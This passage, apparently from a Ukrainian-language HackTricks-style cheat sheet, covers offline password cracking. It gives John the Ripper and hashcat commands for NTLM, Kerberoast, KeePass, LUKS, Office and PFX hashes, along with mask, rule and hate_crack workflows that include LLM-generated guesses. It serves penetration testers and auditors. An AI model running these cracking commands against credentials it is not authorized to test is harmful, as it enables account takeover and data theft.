john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Атака Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Образ LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Спосіб 1

Встановлення: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Спосіб 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Ще один посібник із перебору LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Закритий ключ PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Головний ключ DPAPI

Використайте [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py), а потім john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Захищений паролем стовпець Open Office

Якщо у вас є файл XLSX зі стовпцем, захищеним паролем, його можна розблокувати:

- **Завантажте його на Google Диск** , і пароль буде автоматично видалено
- Щоб **видалити** його **вручну**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Сертифікати PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Інструменти

**Приклади хешів:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Ідентифікатор хешу

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Словники

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Каонаші**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists — паролі**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Інструменти для створення словників**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): розширений генератор клавіатурних прогулянок із налаштовуваними базовими символами, розкладкою клавіатури та маршрутами.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Мутації John

Прочитайте _**/etc/john/john.conf**_ і налаштуйте його

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Атаки Hashcat

- **Атака за словником** (`-a 0`) із правилами

**Hashcat** уже містить **папку з правилами** , але [**тут можна знайти й інші цікаві правила**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Пояснення та профілювання файлів правил

Правила Hashcat виконують опкоди зліва направо. Це легко неправильно зрозуміти, коли операції виконуються в позиції нуль: `^e ^h ^t` додає на початок `e`, потім `h`, а потім `t`, і таким чином перетворює `password` на `thepassword`. Заміни — це порівняння байтів із урахуванням регістру, тому правило на зразок `sa@` нічого не змінить у рядку з великою літерою `A`. Перш ніж витрачати на незнайомі правила час GPU, перевірте їх на репрезентативних базових словах у нижньому, верхньому та змішаному регістрі.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) може показати кожен проміжний варіант і підсумувати розподіл опкодів у цілому файлі правил. Статична кількість опкодів показує, чи файл переважно додає символи в кінець або на початок, замінює їх чи обрізає. Це не доводить, що правило зламає пароль, але допомагає вибрати набір правил, який відповідає спостережуваним шаблонам паролів цільової групи.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Скорочуйте надлишкові правила за допомогою журналів налагодження

Режим налагодження Hashcat записує перетворення правил окремо від звичайного виводу стану та результатів. Режим `4` записує `baseword:rule:candidate`; режим `5` додає вихідний список слів. Завжди явно задавайте `--debug-file`. Інакше Hashcat відкриває `hashcat.debugfile` у каталозі профілю, а перенаправлення stdout захоплює потік консолі, а не ці записи. Файли налагодження відкриваються в режимі дописування, тож перед новим вимірюванням видаліть старий файл або ротируйте його; захистіть файл, оскільки він містить базові слова та варіанти у відкритому тексті.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Використовуйте `frequency`, щоб знайти правила, які застосовувалися найчастіше, `basewords`, щоб виміряти охоплення різних вхідних даних, і `candidates`, щоб підрахувати різні результати. Зазвичай найкраще починати скорочення з ранжування варіантів, оскільки навіть правило, яке часто застосовується, може зводити багато вхідних даних до однакових варіантів. Скопіюйте найцінніші правила в менший файл, запустіть його повторно для решти хешів і порівняйте звіти запусків. Режим `5` також показує, чи кожен вихідний список слів додає корисні базові слова; примусово задайте режим розбору за допомогою `--debug-mode 4` або `--debug-mode 5`, якщо двокрапки в даних роблять автоматичне визначення неоднозначним.<sup>[[6]](#references)[[9]](#references)</sup>

- Атака **комбінатором списків слів**

За допомогою hashcat можна **об’єднати 2 списки слів в 1** .\
Якщо список 1 містив слово **"hello"** , а другий — 2 рядки зі словами **"world"** і **"earth"**. Буде згенеровано слова `helloworld` і `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Атаки комбінатором на основі граматики (приклад із зашифрованим документом Office)

Пароль може бути довгим і містити кілька класів символів, але водночас мати невеликий **ефективний простір пошуку** , якщо він відповідає відомій граматиці. Для зашифрованого документа Office, отриманого під час авторизованої оцінки безпеки, `office2john.py` витягує запис перевірки пароля; це дає змогу підбирати пароль локально, без блокувань, обмежень частоти спроб чи MFA. Це не обходить шифрування документа.<sup>[[2]](#references)[[5]](#references)</sup>

Видаліть поле імені файлу, яке додає John, щоб Hashcat отримав лише верифікатор:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Виберіть `-m` за витягнутим префіксом, а не за розширенням файлу. Hashcat зіставляє `$office$*2007*`, `$office$*2010*` і `$office$*2013*` з режимами `9400`, `9500` і `9600`; застарілі записи `$oldoffice$0/$1` і `$oldoffice$3/$4` використовують відповідно режими `9700` і `9800`.<sup>[[3]](#references)</sup>

Якщо відомості про повторне використання паролів, політики, підказки або люди, знайомі з користувачем, дають змогу виявити граматику на зразок `<word><number><optional !><word>`, сформуйте з префікса, який можна незалежно перелічити, лівий словник. У цьому прикладі перевіряються числа від `0` до `99`; замініть діапазон і перетворення відповідно до даних оцінювання.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Режим атаки Hashcat `1` додає кожен рядок правого словника до кожного рядка лівого словника, тож файли з `L` і `R` рядками дають `L × R` кандидатів до застосування будь-яких правил. Наведена команда призначена саме для застарілого запису `$oldoffice$3/$4`; для інших форматів Office змініть режим.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Цей шаблон попередньої обробки підходить і для інших форматів, які можна перевірити офлайн: перелічіть лише правдоподібні варіанти регістру, дат, роздільників, цифр або пунктуації для одного компонента, а потім об’єднайте його з рештою компонента замість перебору всіх можливих варіантів повної номінальної довжини.<sup>[[4]](#references)[[5]](#references)</sup>

- **Атака за маскою** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Перевіряйте файли `.hcmask` перед запуском

Некоректний рядок може загубитися серед правильних масок, тому перед запуском атаки перевірте весь файл і оцінену кількість можливих ключів. HashcatRosetta повідомляє про рядок із помилкою та повертає ненульовий код завершення, якщо маска некоректна, тому таку перевірку зручно виконувати у скриптах або CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Не нормалізуйте файли масок за допомогою універсальних парсерів CSV або тексту. Hashcat підтримує користувацькі набори символів від `?1` до `?8`, трактує `#` як коментар лише тоді, коли він стоїть першим байтом, і за один прохід видаляє екранування зворотною скісною рискою, перш ніж інтерпретувати токени `?`. Отже, пробіли перед `#` на початку рядка є даними маски, а екранування може змінити те, чи є послідовність літералом, чи токеном набору символів.<sup>[[6]](#references)[[9]](#references)</sup>

- Атака «Словник + маска» (`-a 6`) / «Маска + словник» (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Навчені на цільових даних проходи Hashcat за допомогою hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) керує локальними проходами Hashcat після того, як ви підготували файл хешів і визначили режим Hashcat для них. Hashcat потрібно встановити окремо. Клонуйте репозиторій із субмодулями, виконайте `make`, а потім запустіть інтерактивний сеанс; приклад режиму `1000` відповідає NTLM і не є універсальним значенням за замовчуванням. Для наявних клонів перед використанням параметрів PCFG і PRINCE-LING потрібно виконати `git submodule update --init --recursive`.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Навчіть граматику на відновлених паролях у відкритому вигляді.** Спершу виконайте прохід зі словником і правилами, а потім навчіть `pcfg_cracker` на паролях у відкритому вигляді, актуальних для цілі. Установіть `pcfgRuleset` у `config.json` на навчений набір правил і виберіть PCFG (пункт меню `20`), щоб передавати ймовірні структури в Hashcat, або PRINCE-LING (`21`), щоб створити базовий список PRINCE з урахуванням граматики. Обмежте кількість генерацій за допомогою `pcfgMaxCandidates` і `pcfgPrinceLingMaxCandidates`; hate_crack не навчає граматику замість вас. PCFG вивчає ймовірність таких структур, як базове слово з цифрами та символами, на відміну від фіксованої граматики в [прикладі комбінатора](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Виводьте правила з відомих паролів.** Spoonman (пункт меню `22`) бере корпус відкритих текстів, зокрема непорожній файл `.out` поточного сеансу, і виводить базові слова з малих літер та правила Hashcat, які відтворюють спостережені паролі. Він ранжує правила за кількістю паролів у корпусі, які вони відтворюють. Почніть із рівня, що охоплює 50% найкращих результатів, і розширюйте його, лише якщо додатковий простір ключів виправданий; поєднуйте похідні базові слова з іншими доречними списками слів, коли охоплення обмежує відсутній корінь, а не мутація. Hashcat приймає не більш як 31 функцію на правило, а його алфавіт позицій охоплює лише індекси `0`–`35`; коли пароль неможливо закодувати, Spoonman використовує буквальне базове слово й правило без операцій. Дуже великі корпуси можуть досягти обмеження лічильника з фіксованим обсягом пам’яті, тож орієнтуйтеся на повідомлене охоплення, а не припускайте, що відтворено все. Перш ніж використовувати результат окремо, див. [поведінку правил Hashcat](#explain-and-profile-rule-files).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Обирайте генератор відповідно до наявних даних.** OMEN (`13`) навчає модель символьних переходів на списку паролів і перераховує кандидатів у порядку ймовірності, обмеженому значенням `omenMaxCandidates`. Натомість метод Маркова для повного перебору (`15`) може створити таблицю `.hcstat2` на основі зламаних хешів у поточному файлі `.out` або вибраному списку та перевірити заданий діапазон довжин у послідовному режимі. Якщо цільові дані — це текст, а не паролі, N-gram (`16`) передає корпус, зокрема вхідні дані gzip, до `ngramX.bin`; стандартний розмір групи — три. Це альтернативи, а не три копії одного й того самого списку кандидатів.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Розширюйте лише невеликі, правдоподібні набори.** Permutation (`17`) переставляє всі символи кожного вхідного слова, тож навіть одне слово з восьми символів дає `8!` перестановок. Combipow (`19`) генерує непорожні комбінації підмножин зі слів короткої парольної фрази; параметр `-s` вставляє пробіли, а інструмент відхиляє понад 63 рядки вхідних даних. Combinator (`6`) може об’єднувати кілька списків слів із роздільниками через `--sepFill`; звичайне з’єднання двох списків описане вище в розділі про [вбудований комбінатор Hashcat](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

**Обмежуйте атаки з поступовим розширенням.** Fingerprint (`5`) ітеративно розширює щойно зламані паролі, збільшуючи довжину фрагментів, замість того щоб щоразу повторно розширювати весь корпус; поріг простору ключів для комбінацій пропускає надмірно великий прохід `-a 1`. Hybrid (`7`) спершу пробує дешевші доповнення `?s?d`, а потім ширші маски додавання на початку й у кінці `?a`; тривалість виконання обмежує параметр `hcatHybridMaxRuntime`. Це важливо, оскільки вартість гібридного проходу дорівнює розміру списку слів, помноженому на простір масок, тож широка маска для великого списку може значно перевищити витрати на початкові проходи.<sup>[[13]](#references)[[14]](#references)</sup>

**Генеруйте кандидатів на основі відновлених паролів за допомогою локальної LLM.** Після того як початковий прохід створив непорожній `<hashfile>.out`, LLM-атака hate_crack (головне меню `12`, підменю **Зламані паролі** `3`) може визначити базові слова, специфічні для цілі, роки, суфікси та регістр символів, а потім передати нових кандидатів до Hashcat. Для невеликих корпусів у запит моделі можна включити відновлені паролі у відкритому вигляді; більші корпуси натомість узагальнюються у статистику. Цей підхід узагальнює спостережувані закономірності, а не лише повторює фіксовані [правила](#explain-and-profile-rule-files) чи [маски](#hashcat-attacks), наведені вище.<sup>[[13]](#references)[[14]](#references)</sup>

Налаштуйте вже запущену локальну модель Ollama у файлі `.env` hate_crack; модель не завантажується автоматично. Параметр `OLLAMA_NO_CLOUD=true` відхиляє моделі з позначкою cloud і адреси зовнішніх кінцевих точок. Самої лише кінцевої точки localhost недостатньо: Ollama може віддалено передавати запити моделі `-cloud`, а запити до моделі можуть містити відновлені паролі у відкритому вигляді або статистику корпусу. Цей параметр усе ще дозволяє кінцеві точки в приватній мережі й не може виключити проксі транспортного рівня, тож перед передаванням даних клієнта перевірте шлях виконання інференсу.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Перш ніж виділяти більший бюджет, порівняйте кількість отриманих кандидатів із дешевшими проходами на основі правил, масок і даних цілі. Модель генерує припущення; Hashcat і далі перевіряє їх за хешами.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Режими Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Злам хешів Linux — файл /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Злам хешів Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Злам хешів поширених програм

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Всередині GoBruteforcer: згенеровані ШІ налаштування серверів за замовчуванням, слабкі паролі та кампанії, зосереджені на криптовалютах](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Вихідний код конвертера John the Ripper `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Приклади хешів Hashcat і режими Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Комбінаторна атака Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Планування облікових даних](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Репозиторій HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Реалізація файлу налагодження Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Довідка командного рядка Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: читання Розетського каменя зламу паролів](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Репозиторій PCFG Cracker і посібник із використання](https://github.com/lakiw/pcfg_cracker)
- [11] [Репозиторій OMEN і посібник користувача](https://github.com/RUB-SysSec/OMEN)
- [12] [Початкова проблема Spoonman і проєктування виведення правил](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Репозиторій hate_crack і документація з атак](https://github.com/trustedsec/hate_crack)
- [14] [Що нового в hate_crack після версії 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Політика hate_crack щодо призначення LLM](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Використання bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Посібник із відновлення пароля bkcrack за відомим відкритим текстом](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Репозиторій BruteSpray і посібник із використання](https://github.com/x90skysn3k/brutespray)
- [19] [Репозиторій bruter і посібник із використання](https://github.com/vflame6/bruter)
- [20] [Посібник користувача Cobalt Strike: запуск Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Налаштування Neo4j: `dbms.security.auth_max_failed_attempts` і `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Блокування користувача Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
